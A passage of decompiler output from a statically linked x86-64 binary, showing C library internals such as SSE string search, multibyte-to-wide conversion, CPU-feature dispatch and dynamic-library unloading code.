                      (ushort)(SUB161(auVar50 >> 0x27,0) & 1) << 4 |
                      (ushort)(SUB161(auVar50 >> 0x2f,0) & 1) << 5 |
                      (ushort)(SUB161(auVar50 >> 0x37,0) & 1) << 6 |
                      (ushort)(SUB161(auVar50 >> 0x3f,0) & 1) << 7 |
                      (ushort)(SUB161(auVar50 >> 0x47,0) & 1) << 8 |
                      (ushort)(SUB161(auVar50 >> 0x4f,0) & 1) << 9 |
                      (ushort)(SUB161(auVar50 >> 0x57,0) & 1) << 10 |
                      (ushort)(SUB161(auVar50 >> 0x5f,0) & 1) << 0xb |
                      (ushort)(SUB161(auVar50 >> 0x67,0) & 1) << 0xc |
                      (ushort)(SUB161(auVar50 >> 0x6f,0) & 1) << 0xd |
                      (ushort)(SUB161(auVar50 >> 0x77,0) & 1) << 0xe |
                      (ushort)(auVar50[0xf] >> 7) << 0xf;
              uVar4 = (ushort)(SUB161(auVar54 >> 7,0) & 1) |
                      (ushort)(SUB161(auVar54 >> 0xf,0) & 1) << 1 |
                      (ushort)(SUB161(auVar54 >> 0x17,0) & 1) << 2 |
                      (ushort)(SUB161(auVar54 >> 0x1f,0) & 1) << 3 |
                      (ushort)(SUB161(auVar54 >> 0x27,0) & 1) << 4 |
                      (ushort)(SUB161(auVar54 >> 0x2f,0) & 1) << 5 |
                      (ushort)(SUB161(auVar54 >> 0x37,0) & 1) << 6 |
                      (ushort)(SUB161(auVar54 >> 0x3f,0) & 1) << 7 |
                      (ushort)(SUB161(auVar54 >> 0x47,0) & 1) << 8 |
                      (ushort)(SUB161(auVar54 >> 0x4f,0) & 1) << 9 |
                      (ushort)(SUB161(auVar54 >> 0x57,0) & 1) << 10 |
                      (ushort)(SUB161(auVar54 >> 0x5f,0) & 1) << 0xb |
                      (ushort)(SUB161(auVar54 >> 0x67,0) & 1) << 0xc |
                      (ushort)(SUB161(auVar54 >> 0x6f,0) & 1) << 0xd |
                      (ushort)(SUB161(auVar54 >> 0x77,0) & 1) << 0xe |
                      (ushort)(auVar54[0xf] >> 7) << 0xf;
              if (uVar3 != 0) {
                lVar34 = 0;
                if (uVar3 != 0) {
                  for (; (uVar3 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
                  }
                }
                *pbVar40 = bVar103;
                pbVar40[1] = bVar104;
                pbVar40[2] = bVar105;
                pbVar40[3] = bVar106;
                pbVar40[4] = bVar107;
                pbVar40[5] = bVar108;
                pbVar40[6] = bVar109;
                pbVar40[7] = bVar110;
                pbVar40[8] = bVar111;
                pbVar40[9] = bVar112;
                pbVar40[10] = bVar113;
                pbVar40[0xb] = bVar114;
                pbVar40[0xc] = bVar115;
                pbVar40[0xd] = bVar116;
                pbVar40[0xe] = bVar117;
                pbVar40[0xf] = bVar118;
                pbVar40[0x10] = bVar119;
                pbVar40[0x11] = bVar120;
                pbVar40[0x12] = bVar121;
                pbVar40[0x13] = bVar122;
                pbVar40[0x14] = bVar123;
                pbVar40[0x15] = bVar124;
                pbVar40[0x16] = bVar125;
                pbVar40[0x17] = bVar126;
                pbVar40[0x18] = bVar127;
                pbVar40[0x19] = bVar128;
                pbVar40[0x1a] = bVar129;
                pbVar40[0x1b] = bVar130;
                pbVar40[0x1c] = bVar131;
                pbVar40[0x1d] = bVar132;
                pbVar40[0x1e] = bVar133;
                pbVar40[0x1f] = bVar134;
                (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
                          (pbVar40 + 0x20,pbVar38 + 0x20,lVar34,
                           &DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4));
                return;
              }
              lVar34 = 0;
              if (uVar4 != 0) {
                for (; (uVar4 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
                }
              }
              *pbVar40 = bVar103;
              pbVar40[1] = bVar104;
              pbVar40[2] = bVar105;
              pbVar40[3] = bVar106;
              pbVar40[4] = bVar107;
              pbVar40[5] = bVar108;
              pbVar40[6] = bVar109;
              pbVar40[7] = bVar110;
              pbVar40[8] = bVar111;
              pbVar40[9] = bVar112;
              pbVar40[10] = bVar113;
              pbVar40[0xb] = bVar114;
              pbVar40[0xc] = bVar115;
              pbVar40[0xd] = bVar116;
              pbVar40[0xe] = bVar117;
              pbVar40[0xf] = bVar118;
              pbVar40[0x10] = bVar119;
              pbVar40[0x11] = bVar120;
              pbVar40[0x12] = bVar121;
              pbVar40[0x13] = bVar122;
              pbVar40[0x14] = bVar123;
              pbVar40[0x15] = bVar124;
              pbVar40[0x16] = bVar125;
              pbVar40[0x17] = bVar126;
              pbVar40[0x18] = bVar127;
              pbVar40[0x19] = bVar128;
              pbVar40[0x1a] = bVar129;
              pbVar40[0x1b] = bVar130;
              pbVar40[0x1c] = bVar131;
              pbVar40[0x1d] = bVar132;
              pbVar40[0x1e] = bVar133;
              pbVar40[0x1f] = bVar134;
              pbVar40[0x20] = bVar135;
              pbVar40[0x21] = bVar136;
              pbVar40[0x22] = bVar137;
              pbVar40[0x23] = bVar138;
              pbVar40[0x24] = bVar139;
              pbVar40[0x25] = bVar140;
              pbVar40[0x26] = bVar141;
              pbVar40[0x27] = bVar142;
              pbVar40[0x28] = bVar143;
              pbVar40[0x29] = bVar144;
              pbVar40[0x2a] = bVar145;
              pbVar40[0x2b] = bVar146;
              pbVar40[0x2c] = bVar147;
              pbVar40[0x2d] = bVar148;
              pbVar40[0x2e] = bVar149;
              pbVar40[0x2f] = bVar150;
              (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
                        (pbVar40 + 0x30,pbVar38 + 0x30,lVar34,
                         &DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4));
              return;
            }
          }
        }
      }
    }
  }
  lVar1 = 0;
  if (uVar35 != 0) {
    for (; (uVar35 >> lVar1 & 1) == 0; lVar1 = lVar1 + 1) {
    }
  }
  (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar1 * 4)))
            ((long)param_1 + (lVar34 - uVar33),uVar37 + lVar34,lVar1,
             &DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar1 * 4));
  return;
}

// ---- FUN_004c29e0 @ 004c29e0 ----

undefined1 * FUN_004c29e0(undefined1 (*param_1) [16],undefined1 (*param_2) [16])

{
  undefined1 *puVar1;
  uint uVar2;
  uint uVar3;
  bool bVar4;
  bool bVar5;
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  
  if ((*param_2)[0] == '\0') {
    return (undefined1 *)0x0;
  }
  uVar2 = (uint)param_2 & 0xf;
  if (((ulong)param_2 & 0xf) != 0) {
    auVar6 = *(undefined1 (*) [16])((ulong)param_2 & 0xfffffffffffffff0);
    auVar8[0] = -(auVar6[0] == '\0');
    auVar8[1] = -(auVar6[1] == '\0');
    auVar8[2] = -(auVar6[2] == '\0');
    auVar8[3] = -(auVar6[3] == '\0');
    auVar8[4] = -(auVar6[4] == '\0');
    auVar8[5] = -(auVar6[5] == '\0');
    auVar8[6] = -(auVar6[6] == '\0');
    auVar8[7] = -(auVar6[7] == '\0');
    auVar8[8] = -(auVar6[8] == '\0');
    auVar8[9] = -(auVar6[9] == '\0');
    auVar8[10] = -(auVar6[10] == '\0');
    auVar8[0xb] = -(auVar6[0xb] == '\0');
    auVar8[0xc] = -(auVar6[0xc] == '\0');
    auVar8[0xd] = -(auVar6[0xd] == '\0');
    auVar8[0xe] = -(auVar6[0xe] == '\0');
    auVar8[0xf] = -(auVar6[0xf] == '\0');
    if ((int)(uint)(ushort)((ushort)(SUB161(auVar8 >> 7,0) & 1) |
                            (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1 |
                            (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
                            (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
                            (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
                            (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
                            (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
                            (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
                            (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
                            (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
                            (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
                            (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
                            (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
                            (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
                            (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe |
                           (ushort)(auVar8[0xf] >> 7) << 0xf) >> (sbyte)uVar2 != 0) {
      auVar6 = pshufb(auVar6,*(undefined1 (*) [16])(&DAT_00521c00 + uVar2));
      goto joined_r0x004c2aab;
    }
  }
  auVar6 = *param_2;
  auVar7[0] = -(auVar6[0] == '\0');
  auVar7[1] = -(auVar6[1] == '\0');
  auVar7[2] = -(auVar6[2] == '\0');
  auVar7[3] = -(auVar6[3] == '\0');
  auVar7[4] = -(auVar6[4] == '\0');
  auVar7[5] = -(auVar6[5] == '\0');
  auVar7[6] = -(auVar6[6] == '\0');
  auVar7[7] = -(auVar6[7] == '\0');
  auVar7[8] = -(auVar6[8] == '\0');
  auVar7[9] = -(auVar6[9] == '\0');
  auVar7[10] = -(auVar6[10] == '\0');
  auVar7[0xb] = -(auVar6[0xb] == '\0');
  auVar7[0xc] = -(auVar6[0xc] == '\0');
  auVar7[0xd] = -(auVar6[0xd] == '\0');
  auVar7[0xe] = -(auVar6[0xe] == '\0');
  bVar5 = auVar6[0xf] == '\0';
  auVar7[0xf] = -bVar5;
  if (((((((((((((((((auVar7 >> 7 & (undefined1  [16])0x1) == (undefined1  [16])0x0 &&
                    (auVar7 >> 0xf & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                   (auVar7 >> 0x17 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                  (auVar7 >> 0x1f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                 (auVar7 >> 0x27 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
                (auVar7 >> 0x2f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
               (auVar7 >> 0x37 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
              (auVar7 >> 0x3f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
             (auVar7 >> 0x47 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
            (auVar7 >> 0x4f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
           (auVar7 >> 0x57 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
          (auVar7 >> 0x5f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
         (auVar7 >> 0x67 & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
        (auVar7 >> 0x6f & (undefined1  [16])0x1) == (undefined1  [16])0x0) &&
       (auVar7 >> 0x77 & (undefined1  [16])0x1) == (undefined1  [16])0x0) && !bVar5) &&
     (param_2[1][0] != '\0')) {
    puVar1 = (undefined1 *)FUN_004c2b10();
    return puVar1;
  }
joined_r0x004c2aab:
  bVar5 = ((ulong)param_1 & 0xf) == 0;
  bVar4 = false;
  if (!bVar5) {
    uVar2 = (uint)param_1 & 0xf;
    auVar8 = pshufb(*(undefined1 (*) [16])((ulong)param_1 & 0xfffffffffffffff0),
                    *(undefined1 (*) [16])(&DAT_00521c00 + uVar2));
    pcmpistri(auVar6,auVar8,2);
    uVar3 = pcmpistri(auVar8,auVar8,0x3a);
    uVar2 = 0x10 - uVar2;
    bVar4 = uVar3 < uVar2;
    bVar5 = uVar3 == uVar2;
    if (bVar4) {
      return (undefined1 *)0x0;
    }
    param_1 = (undefined1 (*) [16])((ulong)param_1 & 0xfffffffffffffff0) + 1;
  }
  uVar2 = pcmpistri(auVar6,*param_1,2);
  if (!bVar4) {
    pcmpistrm(auVar6,*param_1,2);
    do {
      if (bVar5) {
        return (undefined1 *)0x0;
      }
      bVar4 = param_1 < (undefined1 (*) [16])0xfffffffffffffff0;
      param_1 = param_1 + 1;
      bVar5 = param_1 == (undefined1 (*) [16])0x0;
      uVar2 = pcmpistri(auVar6,*param_1,2);
    } while (bVar4);
  }
  return *param_1 + uVar2;
}

// ---- FUN_004c2b10 @ 004c2b10 ----

char * FUN_004c2b10(long param_1)

{
  long lVar1;
  char *pcVar2;
  
  lVar1 = thunk_FUN_0043ebf0();
  pcVar2 = (char *)(lVar1 + param_1);
  if (*(char *)(lVar1 + param_1) == '\0') {
    pcVar2 = (char *)0x0;
  }
  return pcVar2;
}

// ---- FUN_004c2b40 @ 004c2b40 ----

void FUN_004c2b40(void)

{
  FUN_004c2b70();
  return;
}

// ---- FUN_004c2b70 @ 004c2b70 ----

long FUN_004c2b70(undefined1 *param_1,long *param_2,long param_3,int *param_4,long *param_5)

{
  long *plVar1;
  uint uVar2;
  long *plVar3;
  long lVar4;
  long lVar5;
  code *pcVar6;
  long lVar7;
  long in_FS_OFFSET;
  undefined1 **local_1a8;
  long *local_1a0;
  undefined1 local_190 [8];
  long local_188;
  undefined8 local_180;
  undefined1 *local_178;
  undefined1 *local_170;
  undefined8 local_168;
  undefined4 local_160;
  int *local_158;
  undefined1 local_148 [256];
  undefined1 local_48 [8];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  plVar1 = *(long **)(*param_5 + 0x20);
  local_160 = 1;
  local_168 = 1;
  plVar3 = (long *)*plVar1;
  local_158 = param_4;
  if (plVar3 == (long *)0x0) {
    FUN_00456240();
    plVar3 = (long *)*plVar1;
  }
  plVar3 = (long *)*plVar3;
  pcVar6 = (code *)plVar3[5];
  if (*plVar3 != 0) {
    pcVar6 = (code *)(((ulong)pcVar6 >> 0x11 | (long)pcVar6 << 0x2f) ^
                     *(ulong *)(in_FS_OFFSET + 0x30));
  }
  lVar4 = *param_2;
  local_188 = lVar4;
  if (param_1 == (undefined1 *)0x0) {
    lVar5 = thunk_FUN_0043ec50(lVar4);
    lVar7 = 0;
    local_180 = *(undefined8 *)local_158;
    local_158 = (int *)&local_180;
    local_170 = local_48;
    do {
      local_1a0 = &local_188;
      local_1a8 = &local_178;
      local_178 = local_148;
      uVar2 = (*pcVar6)(plVar3,local_1a8,local_1a0,lVar4 + 1 + lVar5,0,local_190,0,1);
      lVar7 = lVar7 + ((long)local_178 - (long)local_148 >> 2);
    } while (uVar2 == 5);
    if ((uVar2 & 0xfffffffb) != 0) {
      if (1 < uVar2 - 6) {
LAB_004c2d59:
        FUN_004200d0("status == __GCONV_OK || status == __GCONV_EMPTY_INPUT || status == __GCONV_ILLEGAL_INPUT || status == __GCONV_INCOMPLETE_INPUT || status == __GCONV_FULL_OUTPUT"
                     ,"mbsrtowcs_l.c",0x93,"__mbsrtowcs_l");
      }
LAB_004c2e7c:
      if (uVar2 != 7) {
        lVar7 = -1;
        *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
      }
      goto LAB_004c2d1c;
    }
    if (*(int *)(local_178 + -4) != 0) {
      FUN_004200d0("((wchar_t *) data.__outbuf)[-1] == L\'\\0\'","mbsrtowcs_l.c",0x5b,
                   "__mbsrtowcs_l");
    }
  }
  else {
    lVar7 = 0;
    local_170 = param_1 + param_3 * 4;
    local_178 = param_1;
    if (param_3 == 0) goto LAB_004c2d1c;
    while( true ) {
      lVar5 = local_188;
      lVar4 = thunk_FUN_0043ed60(local_188,param_3);
      lVar4 = lVar5 + 1 + lVar4;
      uVar2 = (*pcVar6)(plVar3,&local_178,&local_188,lVar4,0,local_190,0,1);
      if (((uVar2 != 4) && (uVar2 != 7)) || (local_188 != lVar4)) break;
      if ((*(char *)(local_188 + -1) == '\0') ||
         (param_3 = (long)local_170 - (long)local_178 >> 2, param_3 == 0)) break;
    }
    *param_2 = local_188;
    lVar7 = (long)local_178 - (long)param_1 >> 2;
    if ((uVar2 & 0xfffffffb) != 0) {
      if (1 < uVar2 - 6) {
        if (uVar2 != 5) goto LAB_004c2d59;
        goto LAB_004c2d1c;
      }
      goto LAB_004c2e7c;
    }
    if (*(int *)(local_178 + -4) != 0) goto LAB_004c2d1c;
    if (lVar7 == 0) {
      FUN_004200d0("result > 0","mbsrtowcs_l.c",0x8a,"__mbsrtowcs_l");
    }
    if (*local_158 != 0) {
      FUN_004200d0("__mbsinit (data.__statep)","mbsrtowcs_l.c",0x8b,"__mbsrtowcs_l");
    }
    *param_2 = 0;
  }
  lVar7 = lVar7 + -1;
LAB_004c2d1c:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return lVar7;
}

// ---- FUN_004c2f00 @ 004c2f00 ----

code * FUN_004c2f00(void)

{
  code *pcVar1;
  
  if (((~DAT_00563b48 & 0x120) == 0) && ((DAT_00563c54 & 0x200) != 0)) {
    if ((~DAT_00563b48 & 0xc0000000) == 0) {
      return FUN_004c3400;
    }
    pcVar1 = FUN_004c3200;
    if (((DAT_00563b48 & 0x800) != 0) || (pcVar1 = FUN_004c3000, (DAT_00563c54 & 0x800) == 0)) {
      return pcVar1;
    }
  }
  pcVar1 = FUN_004c37b0;
  if ((DAT_00563b2c._2_1_ & 8) == 0) {
    pcVar1 = FUN_004c3570;
  }
  return pcVar1;
}

// ---- FUN_004c2f80 @ 004c2f80 ----

code * FUN_004c2f80(void)

{
  code *pcVar1;
  
  if (((~DAT_00563b48 & 0x120) == 0) && ((DAT_00563c54 & 0x200) != 0)) {
    if ((~DAT_00563b48 & 0xc0000000) == 0) {
      return FUN_004c4080;
    }
    pcVar1 = FUN_004c3ce0;
    if (((DAT_00563b48 & 0x800) != 0) || (pcVar1 = FUN_004c3960, (DAT_00563c54 & 0x800) == 0)) {
      return pcVar1;
    }
  }
  pcVar1 = FUN_004c42b0;
  if ((DAT_00563b2c._2_1_ & 8) == 0) {
    pcVar1 = FUN_004c44e0;
  }
  return pcVar1;
}

// ---- FUN_004c4c20 @ 004c4c20 ----

undefined4 * FUN_004c4c20(void)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  undefined4 *puVar4;
  long lVar5;
  undefined4 *puVar6;
  ulong uVar7;
  ulong uVar8;
  uint *puVar9;
  ulong uVar10;
  long *plVar11;
  uint *puVar12;
  uint *puVar13;
  ulong uVar14;
  long *plVar15;
  long in_FS_OFFSET;
  undefined1 local_68 [16];
  undefined1 local_58 [16];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_68 = (undefined1  [16])0x0;
  local_58 = (undefined1  [16])0x0;
  iVar2 = FUN_004c5340(local_68);
  puVar4 = (undefined4 *)0x0;
  if (iVar2 < 0) goto LAB_004c4e2c;
  iVar2 = FUN_004c4fb0(local_68,0x12);
  if (iVar2 < 0) {
LAB_004c4e99:
    puVar4 = (undefined4 *)0x0;
  }
  else {
    plVar15 = (long *)local_58._0_8_;
    if ((long *)local_58._0_8_ == (long *)0x0) {
      puVar6 = (undefined4 *)FUN_0043c4b0(0x10);
      puVar4 = puVar6;
      if (puVar6 == (undefined4 *)0x0) goto LAB_004c4e8b;
    }
    else {
      iVar2 = 0;
      plVar11 = (long *)local_58._0_8_;
      do {
        puVar9 = (uint *)plVar11[1];
        if (puVar9 != (uint *)0x0) {
          for (uVar7 = plVar11[2]; 0xf < uVar7; uVar7 = uVar7 - uVar14) {
            uVar3 = *puVar9;
            if ((uVar3 < 0x10) || (uVar7 < uVar3)) break;
            if ((puVar9[3] == local_68._4_4_) && (puVar9[2] == *(uint *)(plVar11 + 3))) {
              if ((short)puVar9[1] == 3) break;
              iVar2 = iVar2 + (uint)((short)puVar9[1] == 0x10);
            }
            uVar14 = (ulong)(uVar3 + 3 & 0xfffffffc);
            puVar9 = (uint *)((long)puVar9 + uVar14);
          }
        }
        plVar11 = (long *)*plVar11;
      } while (plVar11 != (long *)0x0);
      puVar4 = (undefined4 *)FUN_0043c4b0((ulong)(iVar2 + 1) << 4);
      if (puVar4 == (undefined4 *)0x0) {
LAB_004c4e8b:
        *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x69;
        goto LAB_004c4e99;
      }
      uVar7 = 0;
      do {
        puVar9 = (uint *)plVar15[1];
        if (puVar9 != (uint *)0x0) {
          for (uVar14 = plVar15[2]; 0xf < uVar14; uVar14 = uVar14 - uVar10) {
            uVar3 = *puVar9;
            if ((uVar3 < 0x10) || (uVar14 < uVar3)) break;
            if ((puVar9[3] == local_68._4_4_) && (puVar9[2] == *(uint *)(plVar15 + 3))) {
              if ((short)puVar9[1] == 3) break;
              if ((short)puVar9[1] == 0x10) {
                uVar10 = (ulong)uVar3 - 0x20;
                puVar13 = puVar4 + uVar7 * 4;
                *puVar13 = puVar9[5];
                if (3 < uVar10) {
                  puVar12 = puVar9 + 8;
                  do {
                    uVar1 = (ushort)*puVar12;
                    if ((uVar10 < uVar1) || (uVar1 < 4)) break;
                    if (*(ushort *)((long)puVar12 + 2) == 3) {
                      lVar5 = FUN_004c1af0(puVar12 + 1,(ulong)uVar1 - 4);
                      *(long *)(puVar13 + 2) = lVar5;
                      if (lVar5 != 0) {
                        uVar3 = *puVar9;
                        uVar7 = (ulong)((int)uVar7 + 1);
                        goto LAB_004c4d40;
                      }
                      *puVar13 = 0;
                      FUN_004c4be0(puVar4);
                      goto LAB_004c4e8b;
                    }
                    uVar8 = (ulong)(uVar1 + 3 & 0x1fffc);
                    uVar10 = uVar10 - uVar8;
                    puVar12 = (uint *)((long)puVar12 + uVar8);
                  } while (3 < uVar10);
                }
                uVar7 = (ulong)((int)uVar7 + 1);
              }
            }
LAB_004c4d40:
            uVar10 = (ulong)(uVar3 + 3 & 0xfffffffc);
            puVar9 = (uint *)((long)puVar9 + uVar10);
          }
        }
        plVar15 = (long *)*plVar15;
      } while (plVar15 != (long *)0x0);
      puVar6 = puVar4 + uVar7 * 4;
    }
    *puVar6 = 0;
    *(undefined8 *)(puVar6 + 2) = 0;
  }
  FUN_004c4f70(local_68);
  FUN_004c5330(local_68);
LAB_004c4e2c:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return puVar4;
  }
  FUN_0045c240();
}

// ---- FUN_004c78b0 @ 004c78b0 ----
void FUN_004c78b0(long param_1,undefined4 param_2)

{
  uint *puVar1;
  long *plVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  long lVar5;
  byte bVar6;
  char cVar7;
  int iVar8;
  undefined **ppuVar9;
  undefined *puVar10;
  uint *puVar11;
  undefined *puVar12;
  undefined4 *puVar13;
  uint uVar14;
  undefined1 *puVar15;
  undefined **ppuVar16;
  uint uVar17;
  undefined **ppuVar18;
  long lVar19;
  undefined4 *puVar20;
  undefined **ppuVar21;
  undefined1 *puVar22;
  ulong uVar23;
  ulong uVar24;
  long lVar25;
  undefined4 uVar26;
  undefined **ppuVar27;
  undefined *puVar28;
  uint uVar29;
  undefined **local_a8;
  undefined **local_a0;
  undefined *local_98;
  uint local_90;
  uint local_8c;
  undefined **local_88;
  undefined1 *local_80;
  undefined4 local_78;
  byte local_72;
  byte local_71;
  undefined **local_70;
  undefined **local_68;
  undefined **local_60;
  undefined **local_58;
  undefined **local_50;
  undefined **local_48;
  undefined **local_40;
  
  local_80 = (undefined1 *)&local_a8;
  local_78 = param_2;
  local_88 = &PTR_DAT_00550500 + (long)*(undefined ***)(param_1 + 0x30) * 0xe;
  ppuVar27 = *(undefined ***)(param_1 + 0x30);
  do {
    DAT_00564268 = 1;
    uVar29 = *(uint *)(local_88 + 1);
    local_40 = (undefined **)(ulong)uVar29;
    uVar24 = (ulong)uVar29 * 8 + 0xf;
    puVar15 = local_80 + -(uVar24 & 0xfffffffffffff000);
    for (puVar22 = local_80; puVar22 != puVar15; puVar22 = puVar22 + -0x1000) {
      *(undefined8 *)(puVar22 + -8) = *(undefined8 *)(puVar22 + -8);
    }
    uVar24 = (ulong)((uint)uVar24 & 0xff0);
    lVar5 = -uVar24;
    if (uVar24 != 0) {
      *(undefined8 *)(puVar22 + -8) = *(undefined8 *)(puVar22 + -8);
    }
    ppuVar9 = (undefined **)((ulong)(puVar22 + lVar5 + 7) & 0xfffffffffffffff8);
    uVar24 = (ulong)(puVar22 + lVar5 + 7) >> 3;
    puVar10 = *local_88;
    if (puVar10 == (undefined *)0x0) {
      if (uVar29 != 0) goto LAB_004c868a;
      local_40 = ppuVar27;
      if (param_1 == 0) {
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c8523;
        FUN_004cae80(ppuVar9,0,0,1);
      }
      else {
        iVar8 = *(int *)(param_1 + 0x424);
        puVar10 = *(undefined **)(uVar24 * 8);
        ppuVar9[iVar8] = puVar10;
        *(int *)(puVar10 + 0x424) = iVar8;
        *(long *)(uVar24 * 8) = param_1;
        *(undefined4 *)(param_1 + 0x424) = 0;
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c845c;
        FUN_004cae80(ppuVar9,0,1,1);
      }
    }
    else {
      uVar14 = 0;
      ppuVar18 = ppuVar9;
      do {
        *(uint *)(puVar10 + 0x424) = uVar14;
        uVar14 = uVar14 + 1;
        puVar10[0x355] = puVar10[0x355] & 0xf3;
        *ppuVar18 = puVar10;
        puVar10 = *(undefined **)(puVar10 + 0x18);
        ppuVar18 = ppuVar18 + 1;
      } while (puVar10 != (undefined *)0x0);
      if (uVar14 != uVar29) {
LAB_004c868a:
        *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c86a9;
        FUN_004200d0("idx == nloaded","dl-close.c",0x9a,"_dl_close_worker");
      }
      if (param_1 != 0) {
        iVar8 = *(int *)(param_1 + 0x424);
        puVar10 = *(undefined **)(uVar24 * 8);
        ppuVar9[iVar8] = puVar10;
        *(int *)(puVar10 + 0x424) = iVar8;
        *(long *)(uVar24 * 8) = param_1;
        *(undefined4 *)(param_1 + 0x424) = 0;
      }
      uVar14 = 0;
      do {
        while (puVar10 = ppuVar9[(int)uVar14], (puVar10[0x355] & 8) != 0) {
LAB_004c79f0:
          uVar14 = uVar14 + 1;
          if (uVar29 <= uVar14) goto LAB_004c7b7e;
        }
        if (((((puVar10[0x354] & 3) != 2) || (*(int *)(puVar10 + 0x350) != 0)) ||
            (puVar10[0x357] != '\0')) ||
           ((*(long *)(puVar10 + 0x498) != 0 || ((puVar10[0x355] & 4) != 0)))) {
          plVar2 = *(long **)(puVar10 + 0x400);
          puVar10[0x355] = puVar10[0x355] | 0xc;
          *(undefined4 *)(puVar10 + 0x424) = 0xffffffff;
          if (plVar2 != (long *)0x0) {
            lVar25 = plVar2[1];
            while (lVar25 != 0) {
              uVar17 = *(uint *)(lVar25 + 0x424);
              if (uVar17 != 0xffffffff) {
                if (((int)uVar17 < 0) || (uVar29 <= uVar17)) {
                  *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7abb;
                  FUN_004200d0("(*lp)->l_idx >= 0 && (*lp)->l_idx < nloaded","dl-close.c",0xca,
                               "_dl_close_worker");
                }
                if ((*(byte *)(lVar25 + 0x355) & 4) == 0) {
                  *(byte *)(lVar25 + 0x355) = *(byte *)(lVar25 + 0x355) | 4;
                  iVar8 = *(int *)(plVar2[1] + 0x424);
                  if (iVar8 <= (int)uVar14) {
                    uVar14 = iVar8 - 1;
                  }
                }
              }
              lVar25 = plVar2[2];
              plVar2 = plVar2 + 1;
            }
          }
          puVar11 = *(uint **)(puVar10 + 0x408);
          if ((puVar11 != (uint *)0x0) && (*puVar11 != 0)) {
            puVar1 = puVar11 + (ulong)*puVar11 * 2;
            do {
              lVar25 = *(long *)(puVar11 + 2);
              uVar17 = *(uint *)(lVar25 + 0x424);
              if (uVar17 != 0xffffffff) {
                if (((int)uVar17 < 0) || (uVar29 <= uVar17)) {
                  *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7b34;
                  FUN_004200d0("jmap->l_idx >= 0 && jmap->l_idx < nloaded","dl-close.c",0xe3,
                               "_dl_close_worker");
                }
                if ((*(byte *)(lVar25 + 0x355) & 4) == 0) {
                  *(byte *)(lVar25 + 0x355) = *(byte *)(lVar25 + 0x355) | 4;
                  if ((int)uVar17 <= (int)uVar14) {
                    uVar14 = uVar17 - 1;
                  }
                }
              }
              puVar11 = puVar11 + 2;
            } while (puVar1 != puVar11);
          }
          goto LAB_004c79f0;
        }
        uVar14 = uVar14 + 1;
      } while (uVar14 < uVar29);
LAB_004c7b7e:
      uVar24 = 0;
      *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c7ba1;
      local_60 = ppuVar27;
      local_58 = ppuVar9;
      FUN_004cae80(ppuVar9,uVar29,param_1 != 0,1);
      ppuVar27 = local_60;
      local_71 = 0;
      uVar14 = 0xffffffff;
      local_48 = (undefined **)((ulong)local_48 & 0xffffffffffffff00);
      local_50 = (undefined **)((ulong)local_50 & 0xffffffff00000000);
      local_8c = uVar29;
      ppuVar9 = local_58;
      do {
        while( true ) {
          puVar10 = ppuVar9[uVar24];
          if (ppuVar27 != *(undefined ***)(puVar10 + 0x30)) {
            *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c85ac;
            FUN_004200d0("imap->l_ns == nsid","dl-close.c",0xfe,"_dl_close_worker");
          }
          bVar6 = puVar10[0x354];
          uVar29 = (uint)uVar24;
          if ((puVar10[0x355] & 4) != 0) break;
          if (((bVar6 & 3) != 2) || (puVar10[0x357] != '\0')) {
            *(undefined8 *)(puVar22 + lVar5 + -8) = 0x4c858d;
            FUN_004200d0("imap->l_type == lt_loaded && !imap->l_nodelete_active","dl-close.c",0x102,
                         "_dl_close_worker");
          }
          if ((bVar6 & 0x10) != 0) {
            local_48 = (undefined **)CONCAT44(local_48._4_4_,uVar14);
